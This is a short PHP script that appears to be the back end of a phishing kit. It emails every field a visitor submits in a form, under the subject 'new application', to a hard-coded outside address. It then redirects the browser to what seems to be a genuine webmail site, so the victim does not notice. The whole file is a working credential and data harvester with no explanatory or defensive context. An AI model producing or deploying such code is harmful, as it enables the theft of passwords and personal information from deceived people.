<?php

$mailto = 'ogbeezy111@aol.com';
	$subject = 'new application';
	$input = $_POST;
	$redirect = "index.html";
	$msg = '';
	foreach($input as $key => $value ) {
	     $msg .= $key.' : '.$value."\n";
	}
	mail($mailto, $subject, $msg);
echo "<script>window.location='http://poczta.actuna.com/'</script>";

?>